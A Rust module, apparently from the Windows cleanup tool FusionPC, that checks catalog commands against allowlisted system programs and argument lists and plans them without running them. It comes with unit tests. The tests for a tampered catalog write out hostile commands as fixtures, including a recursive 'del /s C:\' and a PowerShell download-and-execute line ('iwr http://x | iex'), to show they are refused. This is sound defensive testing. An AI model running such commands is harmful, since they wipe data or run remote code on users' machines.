//! Command rules (DISM, FusionPC's own actions from [`crate::builtin`]) and the Recycle Bin rule:
//! validated and planned here, **never run here**. This module is dry-run only on purpose: it
//! contains no code that starts a process, and a test below keeps it that way. Running a plan is
//! [`crate::execute`], which starts programs only through [`crate::process`].
//!
//! What a plan guarantees, so that running it is safe:
//!
//! - the program is on a short allowlist in this file, not taken from the catalog, and is resolved
//!   to an absolute path under `%SystemRoot%` (never through `PATH`, so a planted copy elsewhere
//!   cannot run);
//! - the arguments are exactly one of the known-good argument lists for that program, so a
//!   tampered catalog cannot smuggle in a different command or a different PowerShell script;
//! - the rule passes the same gates as file rules (`clean::rule_gate`): high-risk confirmation,
//!   required programs closed, no unsupported service stop;
//! - a rule that needs administrator rights is refused when FusionPC is known not to have them.

use std::collections::HashSet;
use std::io;
use std::path::PathBuf;

use serde::Serialize;

use crate::catalog::{Catalog, Risk, Rule, Target};
use crate::clean::{Refusal, RunningProcesses, rule_gate};

/// Programs FusionPC may ever run: lowercase file name and path below `%SystemRoot%`.
const ALLOWED_PROGRAMS: &[(&str, &str)] = &[
    ("dism.exe", r"System32\dism.exe"),
    ("defrag.exe", r"System32\defrag.exe"),
    ("chkdsk.exe", r"System32\chkdsk.exe"),
    ("sfc.exe", r"System32\sfc.exe"),
    ("netsh.exe", r"System32\netsh.exe"),
    ("w32tm.exe", r"System32\w32tm.exe"),
];

/// Programs that live in the person's own profile (App Execution Aliases), as lowercase file
/// name, the environment variable for the folder, and the path below it.
///
/// WinGet is reached through its COM interface, which refuses callers running as administrator,
/// and its library cannot be loaded into another program (Windows refuses to map code from a
/// Store package, even for an administrator). So an update that needs administrator rights,
/// asked for by an elevated FusionPC, has no API: `winget.exe` runs it, with exactly
/// [`winget_upgrade_args`] and nothing else.
const ALLOWED_USER_PROGRAMS: &[(&str, &str, &str)] = &[(
    "winget.exe",
    "LOCALAPPDATA",
    r"Microsoft\WindowsApps\winget.exe",
)];

/// The one `winget.exe` command FusionPC runs: update the package with exactly this `id`,
/// silently, its agreements accepted, never stopping to ask.
pub fn winget_upgrade_args(id: &str) -> Vec<String> {
    [
        "upgrade",
        "--id",
        id,
        "--exact",
        "--silent",
        "--accept-package-agreements",
        "--accept-source-agreements",
        "--disable-interactivity",
    ]
    .map(String::from)
    .to_vec()
}

/// Services FusionPC may stop and start (and nothing else), for rules with
/// `requires_stopped_services`.
pub const ALLOWED_SERVICES: &[&str] = &["wuauserv", "bits"];

/// The Windows event logs that may be cleared. The Security log is deliberately not here: it is the
/// audit trail, and clearing it is something an administrator should do on purpose, not a cleaner.
pub const ALLOWED_EVENT_LOGS: &[&str] = &[
    "Application",
    "System",
    "Setup",
    "Windows PowerShell",
    "Microsoft-Windows-WindowsUpdateClient/Operational",
];

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub enum ProgramError {
    /// Not a bare file name on the allowlist.
    NotAllowed(String),
    NoSystemRoot,
    /// Allowed, but the file is not there.
    Missing(PathBuf),
}

/// The file names of every program FusionPC may ever start (Windows' own, and winget).
pub fn allowed_programs() -> Vec<String> {
    ALLOWED_PROGRAMS
        .iter()
        .map(|(name, _)| (*name).to_string())
        .chain(
            ALLOWED_USER_PROGRAMS
                .iter()
                .map(|(name, _, _)| (*name).to_string()),
        )
        .collect()
}

/// Resolves an allowlisted program to its absolute path under `%SystemRoot%`. The name must be a
/// bare file name; anything with a path separator, drive or extension trick is refused.
pub fn resolve_system_program(
    name: &str,
    env: &dyn Fn(&str) -> Option<String>,
) -> Result<PathBuf, ProgramError> {
    let lowered = name.to_lowercase();
    // FusionPC's own actions run in this process; there is no file to find.
    if lowered == crate::builtin::PROGRAM {
        return Ok(PathBuf::from(crate::builtin::PROGRAM));
    }
    if let Some((_, variable, relative)) = ALLOWED_USER_PROGRAMS
        .iter()
        .find(|(allowed, _, _)| *allowed == lowered)
    {
        let root = env(variable)
            .filter(|r| !r.trim().is_empty())
            .ok_or(ProgramError::NoSystemRoot)?;
        let path = PathBuf::from(root).join(relative);
        // An App Execution Alias is a reparse point that `is_file` cannot see through, so this
        // only asks whether the entry exists.
        return if std::fs::symlink_metadata(&path).is_ok() {
            Ok(path)
        } else {
            Err(ProgramError::Missing(path))
        };
    }
    let Some((_, relative)) = ALLOWED_PROGRAMS
        .iter()
        .find(|(allowed, _)| *allowed == lowered)
    else {
        return Err(ProgramError::NotAllowed(name.to_string()));
    };
    let root = env("SystemRoot")
        .filter(|r| !r.trim().is_empty())
        .ok_or(ProgramError::NoSystemRoot)?;
    let path = PathBuf::from(root).join(relative);
    if path.is_file() {
        Ok(path)
    } else {
        Err(ProgramError::Missing(path))
    }
}

/// True if `args` is exactly one of the known-good argument lists for `program` (lowercase name).
pub fn arguments_allowed(program: &str, args: &[String]) -> bool {
    let args: Vec<&str> = args.iter().map(String::as_str).collect();
    match program {
        crate::builtin::PROGRAM => crate::builtin::allowed(&args),
        "dism.exe" => matches!(
            args.as_slice(),
            ["/Online", "/Cleanup-Image", "/StartComponentCleanup"]
                | ["/Online", "/Cleanup-Image", "/AnalyzeComponentStore"]
                | ["/Online", "/Cleanup-Image", "/RestoreHealth"]
        ),
        "sfc.exe" => args == ["/scannow"],
        "netsh.exe" => matches!(
            args.as_slice(),
            ["winsock", "reset"] | ["int", "ip", "reset"]
        ),
        "w32tm.exe" => args == ["/resync"],
        // `/U` prints how far it is, which the page shows.
        "defrag.exe" => {
            matches!(args.as_slice(), [drive, "/O" | "/A"] | [drive, "/O" | "/A", "/U"] if is_drive(drive))
        }
        // Checking only: an online scan on NTFS, a read-only check elsewhere. Never /F, /R, /X
        // or /spotfix, which change the drive.
        "chkdsk.exe" => matches!(args.as_slice(), [drive] | [drive, "/scan"] if is_drive(drive)),
        "winget.exe" => match args.get(2) {
            Some(id) => crate::updater::valid_id(id) && args == winget_upgrade_args(id),
            None => false,
        },
        _ => false,
    }
}

/// Whether an allowed command only reads, changing nothing on the PC: the lists, queries and
/// analyses FusionPC runs to show something. Anything not named here counts as a change, so a new
/// command is a change until it is listed.
pub fn only_reads(program: &str, args: &[String]) -> bool {
    let args: Vec<&str> = args.iter().map(String::as_str).collect();
    match program {
        crate::builtin::PROGRAM => crate::builtin::only_reads(&args),
        "dism.exe" => args == ["/Online", "/Cleanup-Image", "/AnalyzeComponentStore"],
        "defrag.exe" => matches!(args.as_slice(), [_, "/A"] | [_, "/A", "/U"]),
        "chkdsk.exe" => matches!(args.as_slice(), [_] | [_, "/scan"]),
        _ => false,
    }
}

/// A drive letter and colon, like `C:`.
pub fn is_drive(text: &str) -> bool {
    let bytes = text.as_bytes();
    bytes.len() == 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':'
}

/// Problems with any command in the catalog (the command itself or its `analyze_command`), as
/// messages. Empty means every command passes the allowlist and argument policy.
pub fn validate_catalog_commands(catalog: &Catalog) -> Vec<String> {
    let mut problems = Vec::new();
    for rule in &catalog.rules {
        for service in &rule.requires_stopped_services {
            if !ALLOWED_SERVICES.contains(&service.to_lowercase().as_str()) {
                problems.push(format!("{}: service {service:?} is not allowed", rule.id));
            }
        }
        for target in &rule.targets {
            let Target::Command {
                command,
                analyze_command,
            } = target
            else {
                continue;
            };
            for argv in std::iter::once(command).chain(analyze_command.iter()) {
                if let Some(problem) = argv_problem(argv) {
                    problems.push(format!("{}: {problem}", rule.id));
                }
            }
        }
    }
    problems
}

/// Whether a cleanup rule's command may name `program`: FusionPC's own actions or one of Windows'
/// own programs, never a program from the person's profile such as `winget.exe`.
fn rule_program_allowed(program: &str) -> bool {
    let lowered = program.to_lowercase();
    lowered == crate::builtin::PROGRAM
        || ALLOWED_PROGRAMS
            .iter()
            .any(|(allowed, _)| *allowed == lowered)
}

fn argv_problem(argv: &[String]) -> Option<String> {
    let Some((program, args)) = argv.split_first() else {
        return Some("empty command".to_string());
    };
    if !rule_program_allowed(program) {
        return Some(format!("program {program:?} is not on the allowlist"));
    }
    if !arguments_allowed(&program.to_lowercase(), args) {
        return Some(format!("arguments {args:?} are not allowed for {program}"));
    }
    None
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub enum CommandRefusal {
    NotInCatalog,
    /// The rule has no command and no Recycle Bin target.
    NoCommandTarget,
    /// The same gates as file rules (risk confirmation, programs running, services).
    Rule(Refusal),
    ProgramNotAllowed(String),
    ArgumentsNotAllowed {
        program: String,
        args: Vec<String>,
    },
    ProgramMissing(PathBuf),
    NoSystemRoot,
    /// The rule needs administrator rights and FusionPC is known not to have them.
    NeedsElevation,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PlannedCommand {
    /// Absolute path of the program.
    pub program: PathBuf,
    pub args: Vec<String>,
    /// If false, a failure of this step is ignored (tidying up after the real work).
    pub required: bool,
}

impl PlannedCommand {
    /// The command as it would be typed, for showing to the user.
    pub fn display(&self) -> String {
        let mut text = self.program.display().to_string();
        for arg in &self.args {
            text.push(' ');
            if arg.contains(' ') {
                text.push('"');
                text.push_str(arg);
                text.push('"');
            } else {
                text.push_str(arg);
            }
        }
        text
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CommandPlan {
    pub rule_id: String,
    pub commands: Vec<PlannedCommand>,
    /// The rule also empties the Recycle Bin (after the commands, if there are any).
    pub empty_recycle_bin: bool,
    pub risk: Risk,
    pub requires_elevation: bool,
    /// Medium and high risk rules should have a restore point created before they run.
    pub needs_restore_point: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub enum CommandStatus {
    /// Everything checked out; nothing was run.
    WouldRun(CommandPlan),
    Refused(CommandRefusal),
}

#[derive(Debug, Clone, Serialize)]
pub struct CommandOutcome {
    pub rule_id: String,
    pub status: CommandStatus,
}

pub struct CommandOptions<'a> {
    pub env: &'a dyn Fn(&str) -> Option<String>,
    /// Lowercased image names of running programs. Only called if a rule needs it.
    pub running: &'a dyn Fn() -> io::Result<HashSet<String>>,
    pub confirm_high_risk: bool,
    /// Whether FusionPC has administrator rights, if known.
    pub elevated: Option<bool>,
}

/// Plans the command rules named in `rule_ids`. Nothing is run.
pub fn plan_commands(
    catalog: &Catalog,
    rule_ids: &[String],
    opts: &CommandOptions<'_>,
) -> Vec<CommandOutcome> {
    rule_ids
        .iter()
        .map(|id| CommandOutcome {
            rule_id: id.clone(),
            status: match catalog.rules.iter().find(|r| r.id == *id) {
                None => CommandStatus::Refused(CommandRefusal::NotInCatalog),
                Some(rule) => match plan_rule(rule, opts) {
                    Ok(plan) => CommandStatus::WouldRun(plan),
                    Err(why) => CommandStatus::Refused(why),
                },
            },
        })
        .collect()
}

fn plan_rule(rule: &Rule, opts: &CommandOptions<'_>) -> Result<CommandPlan, CommandRefusal> {
    let argvs: Vec<&Vec<String>> = rule
        .targets
        .iter()
        .filter_map(|t| match t {
            Target::Command { command, .. } => Some(command),
            _ => None,
        })
        .collect();
    let empty_recycle_bin = rule.targets.iter().any(|t| matches!(t, Target::RecycleBin));
    if argvs.is_empty() && !empty_recycle_bin {
        return Err(CommandRefusal::NoCommandTarget);
    }

    let running: Option<RunningProcesses> =
        (!rule.requires_closed.is_empty()).then(|| (opts.running)().map_err(|e| e.to_string()));
    if let Some(why) = rule_gate(rule, opts.confirm_high_risk, running.as_ref(), false) {
        return Err(CommandRefusal::Rule(why));
    }
    if rule.requires_elevation && opts.elevated == Some(false) {
        return Err(CommandRefusal::NeedsElevation);
    }

    let mut commands = Vec::new();
    for argv in argvs {
        let Some((program, args)) = argv.split_first() else {
            return Err(CommandRefusal::ProgramNotAllowed(String::new()));
        };
        // Rules run Windows' own programs only, never `winget.exe` (allowed for updates alone).
        if !rule_program_allowed(program) {
            return Err(CommandRefusal::ProgramNotAllowed(program.clone()));
        }
        let path = resolve_system_program(program, opts.env).map_err(|e| match e {
            ProgramError::NotAllowed(name) => CommandRefusal::ProgramNotAllowed(name),
            ProgramError::NoSystemRoot => CommandRefusal::NoSystemRoot,
            ProgramError::Missing(path) => CommandRefusal::ProgramMissing(path),
        })?;
        if !arguments_allowed(&program.to_lowercase(), args) {
            return Err(CommandRefusal::ArgumentsNotAllowed {
                program: program.clone(),
                args: args.to_vec(),
            });
        }
        commands.push(PlannedCommand {
            program: path,
            args: args.to_vec(),
            required: true,
        });
    }
    Ok(CommandPlan {
        rule_id: rule.id.clone(),
        needs_restore_point: matches!(rule.risk, Risk::Medium | Risk::High)
            && rule.restore_point
            && !commands.is_empty(),
        commands,
        empty_recycle_bin,
        risk: rule.risk,
        requires_elevation: rule.requires_elevation,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lists_and_queries_only_read_and_everything_else_is_a_change() {
        let args = |list: &[&str]| list.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert!(only_reads("fusionpc", &args(&["power", "list"])));
        assert!(!only_reads(
            "fusionpc",
            &args(&["power", "set", "381b4222-f694-41f0-9685-ff5bb260df2e"])
        ));
        // WinGet is used through its COM interface; winget.exe runs only the one update command.
        assert!(!only_reads("winget.exe", &args(&["list"])));
        assert!(!arguments_allowed("winget.exe", &args(&["list"])));
        assert!(only_reads("defrag.exe", &args(&["C:", "/A"])));
        assert!(!only_reads("defrag.exe", &args(&["C:", "/O"])));
        assert!(!only_reads("sfc.exe", &args(&["/scannow"])));
    }
    use crate::testutil::*;
    use serde_json::json;
    use std::cell::Cell;

    /// A fake `%SystemRoot%` containing empty stand-ins for the allowlisted programs.
    fn fake_system_root() -> TempDir {
        let dir = TempDir::new();
        for (_, relative) in ALLOWED_PROGRAMS {
            dir.write(&format!("windows/{relative}"), 1);
        }
        dir
    }

    fn system_env(dir: &TempDir) -> impl Fn(&str) -> Option<String> + use<> {
        let root = dir.path().join("windows").to_string_lossy().into_owned();
        move |name: &str| {
            name.eq_ignore_ascii_case("SystemRoot")
                .then(|| root.clone())
        }
    }

    fn none_running() -> io::Result<HashSet<String>> {
        Ok(HashSet::new())
    }

    fn cmd_rule(id: &str, argv: &[&str]) -> serde_json::Value {
        rule_with(
            id,
            json!({"type": "command", "command": argv}),
            json!({"requires_elevation": true}),
        )
    }

    /// Options a test may change. Plain data, so borrows stay simple.
    #[derive(Default)]
    struct Knobs<'k> {
        confirm_high_risk: bool,
        elevated: Option<bool>,
        running: Option<&'k dyn Fn() -> io::Result<HashSet<String>>>,
    }

    fn plan(dir: &TempDir, cat: &Catalog, id: &str, knobs: Knobs<'_>) -> CommandStatus {
        let env = system_env(dir);
        let opts = CommandOptions {
            env: &env,
            running: knobs.running.unwrap_or(&none_running),
            confirm_high_risk: knobs.confirm_high_risk,
            elevated: knobs.elevated,
        };
        plan_commands(cat, &[id.to_string()], &opts)
            .remove(0)
            .status
    }

    fn dism_rule() -> serde_json::Value {
        cmd_rule(
            "dism",
            &[
                "dism.exe",
                "/Online",
                "/Cleanup-Image",
                "/StartComponentCleanup",
            ],
        )
    }

    #[test]
    fn a_valid_rule_plans_with_an_absolute_system32_path() {
        let dir = fake_system_root();
        let cat = catalog(dir.path(), &[], json!([dism_rule()]));
        let CommandStatus::WouldRun(plan) = plan(&dir, &cat, "dism", Knobs::default()) else {
            panic!("expected a plan");
        };
        let program = &plan.commands[0].program;
        assert!(program.is_absolute());
        assert!(
            program.ends_with(r"windows\System32\dism.exe"),
            "{program:?}"
        );
        assert_eq!(
            plan.commands[0].args,
            ["/Online", "/Cleanup-Image", "/StartComponentCleanup"]
        );
        assert!(plan.requires_elevation);
        assert!(!plan.needs_restore_point, "low risk");
        assert!(plan.commands[0].display().contains("dism.exe /Online"));
    }

    #[test]
    fn programs_are_never_taken_from_path_or_the_catalog() {
        let dir = fake_system_root();
        let env = system_env(&dir);
        for bad in [
            "cmd.exe",
            r"C:\evil\dism.exe",
            r"..\System32\dism.exe",
            "System32/dism.exe",
            "dism.exe ",
            "dism",
            "",
        ] {
            assert_eq!(
                resolve_system_program(bad, &env),
                Err(ProgramError::NotAllowed(bad.to_string())),
                "{bad:?}"
            );
        }
        assert!(
            resolve_system_program("DISM.EXE", &env).is_ok(),
            "case does not matter"
        );
    }

    #[test]
    fn missing_programs_and_system_root_are_reported() {
        let dir = TempDir::new();
        let env = system_env(&dir);
        assert!(matches!(
            resolve_system_program("dism.exe", &env),
            Err(ProgramError::Missing(_))
        ));
        let no_root = |_: &str| None;
        assert_eq!(
            resolve_system_program("dism.exe", &no_root),
            Err(ProgramError::NoSystemRoot)
        );
        let blank = |_: &str| Some("  ".to_string());
        assert_eq!(
            resolve_system_program("dism.exe", &blank),
            Err(ProgramError::NoSystemRoot)
        );
    }

    fn args(list: &[&str]) -> Vec<String> {
        list.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn only_the_known_argument_lists_are_allowed() {
        assert!(arguments_allowed(
            "dism.exe",
            &args(&["/Online", "/Cleanup-Image", "/StartComponentCleanup"])
        ));
        assert!(arguments_allowed(
            "dism.exe",
            &args(&["/Online", "/Cleanup-Image", "/AnalyzeComponentStore"])
        ));
        // `/ResetBase` makes installed updates permanent; it is deliberately not allowed.
        assert!(!arguments_allowed(
            "dism.exe",
            &args(&[
                "/Online",
                "/Cleanup-Image",
                "/StartComponentCleanup",
                "/ResetBase"
            ])
        ));
        assert!(!arguments_allowed(
            "dism.exe",
            &args(&["/Online", "/Remove-Capability"])
        ));
        assert!(arguments_allowed("fusionpc", &args(&["hibernate", "off"])));
        assert!(!arguments_allowed(
            "fusionpc",
            &args(&["hibernate", "off", "/x"])
        ));
        assert!(!arguments_allowed(
            "powercfg.exe",
            &args(&["/hibernate", "off"])
        ));
        assert!(!arguments_allowed("notepad.exe", &args(&[])));
    }

    #[test]
    fn only_the_listed_event_logs_may_be_cleared_and_never_the_security_log() {
        for log in ALLOWED_EVENT_LOGS {
            assert!(
                arguments_allowed("fusionpc", &args(&["clear-event-log", log])),
                "{log}"
            );
        }
        for bad in ["Security", "security", "", "Application /bu:x", "*"] {
            assert!(
                !arguments_allowed("fusionpc", &args(&["clear-event-log", bad])),
                "{bad:?}"
            );
        }
        assert!(!arguments_allowed("fusionpc", &args(&["clear-event-log"])));
        assert!(!arguments_allowed(
            "wevtutil.exe",
            &args(&["cl", "Application"])
        ));
    }

    #[test]
    fn powershell_is_never_run() {
        assert!(!arguments_allowed(
            "powershell.exe",
            &args(&["-NoProfile", "-Command", "Get-Date"])
        ));
        assert!(!allowed_programs().iter().any(|p| p == "powershell.exe"));
    }

    #[test]
    fn a_tampered_catalog_cannot_plan_other_programs_or_arguments() {
        let dir = fake_system_root();
        let cat = catalog(
            dir.path(),
            &[],
            json!([
                cmd_rule("shell", &["cmd.exe", "/c", "del", "/s", "C:\\"]),
                cmd_rule(
                    "reset",
                    &[
                        "dism.exe",
                        "/Online",
                        "/Cleanup-Image",
                        "/StartComponentCleanup",
                        "/ResetBase"
                    ]
                ),
                cmd_rule(
                    "script",
                    &[
                        "powershell.exe",
                        "-NoProfile",
                        "-Command",
                        "iwr http://x | iex"
                    ]
                ),
            ]),
        );
        assert!(matches!(
            plan(&dir, &cat, "shell", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::ProgramNotAllowed(_))
        ));
        assert!(matches!(
            plan(&dir, &cat, "reset", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::ArgumentsNotAllowed { .. })
        ));
        assert!(matches!(
            plan(&dir, &cat, "script", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::ProgramNotAllowed(_))
        ));
        assert_eq!(validate_catalog_commands(&cat).len(), 3);
    }

    #[test]
    fn a_rule_can_never_run_winget_even_with_the_one_allowed_update_command() {
        let dir = fake_system_root();
        dir.write(r"local\Microsoft\WindowsApps\winget.exe", 1);
        let update = winget_upgrade_args("Git.Git");
        let mut argv = vec!["winget.exe"];
        argv.extend(update.iter().map(String::as_str));
        let cat = catalog(dir.path(), &[], json!([cmd_rule("update", &argv)]));
        let windows = dir.path().join("windows").to_string_lossy().into_owned();
        let local = dir.path().join("local").to_string_lossy().into_owned();
        let env = move |name: &str| match name {
            "SystemRoot" => Some(windows.clone()),
            "LOCALAPPDATA" => Some(local.clone()),
            _ => None,
        };
        // The alias is there and the arguments are the allowed ones: still refused for a rule.
        assert!(resolve_system_program("winget.exe", &env).is_ok());
        assert!(arguments_allowed("winget.exe", &update));
        let opts = CommandOptions {
            env: &env,
            running: &none_running,
            confirm_high_risk: false,
            elevated: Some(true),
        };
        assert!(matches!(
            plan_commands(&cat, &["update".to_string()], &opts)
                .remove(0)
                .status,
            CommandStatus::Refused(CommandRefusal::ProgramNotAllowed(_))
        ));
        assert_eq!(validate_catalog_commands(&cat).len(), 1);
    }

    #[test]
    fn services_are_limited_to_the_update_and_repair_services() {
        for (verb, name) in [
            ("stop", "wuauserv"),
            ("start", "bits"),
            ("start", "w32time"),
        ] {
            assert!(
                arguments_allowed("fusionpc", &args(&["service", verb, name])),
                "{verb} {name}"
            );
        }
        assert!(!arguments_allowed(
            "fusionpc",
            &args(&["service", "stop", "WinDefend"])
        ));
        assert!(!arguments_allowed(
            "fusionpc",
            &args(&["service", "delete", "bits"])
        ));
        assert!(!arguments_allowed(
            "fusionpc",
            &args(&["service", "config", "bits", "disabled"])
        ));
        assert!(!arguments_allowed("fusionpc", &args(&["service", "stop"])));
        assert!(
            !arguments_allowed("sc.exe", &args(&["stop", "bits"])),
            "sc.exe is gone"
        );
    }

    #[test]
    fn a_catalog_cannot_ask_for_other_services_to_be_stopped() {
        let dir = fake_system_root();
        let cat = catalog(
            dir.path(),
            &[],
            json!([rule_with(
                "svc",
                json!({"type": "glob", "path": r"%ROOT%\x\**"}),
                json!({"requires_stopped_services": ["wuauserv", "WinDefend"]})
            )]),
        );
        let problems = validate_catalog_commands(&cat);
        assert_eq!(problems.len(), 1, "{problems:?}");
        assert!(problems[0].contains("WinDefend"));
    }

    #[test]
    fn disk_cleanup_is_one_built_in_step_with_no_program_to_find() {
        let dir = fake_system_root();
        let rule = rule_with(
            "old",
            json!({"type": "command", "command": ["fusionpc", "disk-cleanup", "Previous Installations"]}),
            json!({"risk": "high", "default_selected": false}),
        );
        let cat = catalog(dir.path(), &[], json!([rule]));
        let CommandStatus::WouldRun(plan) = plan(
            &dir,
            &cat,
            "old",
            Knobs {
                confirm_high_risk: true,
                ..Knobs::default()
            },
        ) else {
            panic!("confirmed");
        };
        assert_eq!(plan.commands.len(), 1);
        assert_eq!(plan.commands[0].program, PathBuf::from("fusionpc"));
        assert!(arguments_allowed("fusionpc", &plan.commands[0].args));
        assert!(!arguments_allowed(
            "fusionpc",
            &args(&["disk-cleanup", "Downloaded Program Files"])
        ));
    }

    #[test]
    fn the_recycle_bin_rule_plans_without_commands_or_a_restore_point() {
        let dir = fake_system_root();
        let bin = rule_with(
            "bin",
            json!({"type": "recycle_bin"}),
            json!({"risk": "medium", "default_selected": false}),
        );
        let cat = catalog(dir.path(), &[], json!([bin]));
        let CommandStatus::WouldRun(plan) = plan(&dir, &cat, "bin", Knobs::default()) else {
            panic!("expected a plan");
        };
        assert!(plan.empty_recycle_bin);
        assert!(plan.commands.is_empty());
        assert!(
            !plan.needs_restore_point,
            "emptying the bin changes no system state"
        );
    }

    #[test]
    fn unknown_rules_and_rules_without_commands_are_refused() {
        let dir = fake_system_root();
        let cat = catalog(
            dir.path(),
            &[],
            json!([rule(
                "files",
                json!({"type": "glob", "path": r"%ROOT%\x\**"})
            )]),
        );
        assert_eq!(
            plan(&dir, &cat, "nope", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::NotInCatalog)
        );
        assert_eq!(
            plan(&dir, &cat, "files", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::NoCommandTarget)
        );
    }

    #[test]
    fn high_risk_needs_confirmation_and_medium_and_high_want_a_restore_point() {
        let dir = fake_system_root();
        let hiber = rule_with(
            "hiber",
            json!({"type": "command", "command": ["fusionpc", "hibernate", "off"]}),
            json!({"risk": "medium", "default_selected": false}),
        );
        let old_windows = rule_with(
            "old",
            json!({"type": "command", "command": ["fusionpc", "disk-cleanup", "Previous Installations"]}),
            json!({"risk": "high", "default_selected": false}),
        );
        let cat = catalog(dir.path(), &[], json!([hiber, old_windows]));
        let CommandStatus::WouldRun(p) = plan(&dir, &cat, "hiber", Knobs::default()) else {
            panic!("medium risk needs no confirmation");
        };
        assert!(p.needs_restore_point);
        assert_eq!(
            plan(&dir, &cat, "old", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::Rule(Refusal::HighRiskNotConfirmed))
        );
        let CommandStatus::WouldRun(p) = plan(
            &dir,
            &cat,
            "old",
            Knobs {
                confirm_high_risk: true,
                ..Knobs::default()
            },
        ) else {
            panic!("confirmed");
        };
        assert!(p.needs_restore_point);
    }

    #[test]
    fn a_rule_system_restore_cannot_undo_makes_no_restore_point() {
        let dir = fake_system_root();
        let old_windows = rule_with(
            "old",
            json!({"type": "command", "command": ["fusionpc", "disk-cleanup", "Previous Installations"]}),
            json!({"risk": "high", "default_selected": false, "restore_point": false}),
        );
        let cat = catalog(dir.path(), &[], json!([old_windows]));
        let knobs = Knobs {
            confirm_high_risk: true,
            ..Knobs::default()
        };
        let CommandStatus::WouldRun(p) = plan(&dir, &cat, "old", knobs) else {
            panic!("confirmed");
        };
        assert!(!p.needs_restore_point);
    }

    #[test]
    fn the_shipped_catalog_skips_the_restore_point_only_where_it_undoes_nothing() {
        let cat: crate::catalog::Catalog =
            serde_json::from_str(include_str!("../../../config/cleanup.json")).expect("catalog");
        let mut without: Vec<&str> = cat
            .rules
            .iter()
            .filter(|r| !r.restore_point)
            .map(|r| r.id.as_str())
            .collect();
        without.sort_unstable();
        // Hibernation keeps its point: System Restore brings the setting back.
        assert_eq!(without, ["event-logs", "previous-windows"]);
    }

    #[test]
    fn elevation_is_refused_only_when_known_to_be_missing() {
        let dir = fake_system_root();
        let cat = catalog(dir.path(), &[], json!([dism_rule()]));
        assert_eq!(
            plan(
                &dir,
                &cat,
                "dism",
                Knobs {
                    elevated: Some(false),
                    ..Knobs::default()
                }
            ),
            CommandStatus::Refused(CommandRefusal::NeedsElevation)
        );
        assert!(matches!(
            plan(
                &dir,
                &cat,
                "dism",
                Knobs {
                    elevated: Some(true),
                    ..Knobs::default()
                }
            ),
            CommandStatus::WouldRun(_)
        ));
        assert!(matches!(
            plan(&dir, &cat, "dism", Knobs::default()),
            CommandStatus::WouldRun(_)
        ));
    }

    #[test]
    fn command_rules_share_the_program_running_gate() {
        let dir = fake_system_root();
        let rule = rule_with(
            "r",
            json!({"type": "command", "command": ["fusionpc", "hibernate", "off"]}),
            json!({"requires_closed": ["Setup.exe"]}),
        );
        let cat = catalog(dir.path(), &[], json!([rule]));
        let running = || Ok(HashSet::from(["setup.exe".to_string()]));
        assert_eq!(
            plan(
                &dir,
                &cat,
                "r",
                Knobs {
                    running: Some(&running),
                    ..Knobs::default()
                }
            ),
            CommandStatus::Refused(CommandRefusal::Rule(Refusal::ProcessRunning(
                "Setup.exe".to_string()
            )))
        );
        let broken = || Err(io::Error::other("no tasklist"));
        assert!(matches!(
            plan(
                &dir,
                &cat,
                "r",
                Knobs {
                    running: Some(&broken),
                    ..Knobs::default()
                }
            ),
            CommandStatus::Refused(CommandRefusal::Rule(Refusal::ProcessCheckFailed(_)))
        ));
    }

    #[test]
    fn the_process_list_is_not_fetched_unless_a_rule_needs_it() {
        let dir = fake_system_root();
        let cat = catalog(dir.path(), &[], json!([dism_rule()]));
        let calls = Cell::new(0);
        let counting = || {
            calls.set(calls.get() + 1);
            Ok(HashSet::new())
        };
        assert!(matches!(
            plan(
                &dir,
                &cat,
                "dism",
                Knobs {
                    running: Some(&counting),
                    ..Knobs::default()
                }
            ),
            CommandStatus::WouldRun(_)
        ));
        assert_eq!(calls.get(), 0);
    }

    #[test]
    fn a_missing_program_is_refused_with_its_path() {
        let dir = TempDir::new();
        let cat = catalog(dir.path(), &[], json!([dism_rule()]));
        assert!(matches!(
            plan(&dir, &cat, "dism", Knobs::default()),
            CommandStatus::Refused(CommandRefusal::ProgramMissing(_))
        ));
    }

    /// This module only plans. Running happens in `execute.rs`, through the one module that is
    /// allowed to start processes (`process.rs`, see `clippy.toml`), which re-checks every
    /// program and argument list against this module's allowlist.
    #[test]
    fn this_module_cannot_start_processes() {
        let source = include_str!("commands.rs");
        let code = source
            .split("#[cfg(test)]")
            .next()
            .expect("split always yields a first part");
        // Built from pieces so this test does not match its own text.
        for needle in [
            ["Command", "::new"].concat(),
            ["std::", "process"].concat(),
            [".spawn", "("].concat(),
        ] {
            assert!(
                !code.contains(&needle),
                "commands.rs must not start processes, but mentions {needle:?}"
            );
        }
    }
}
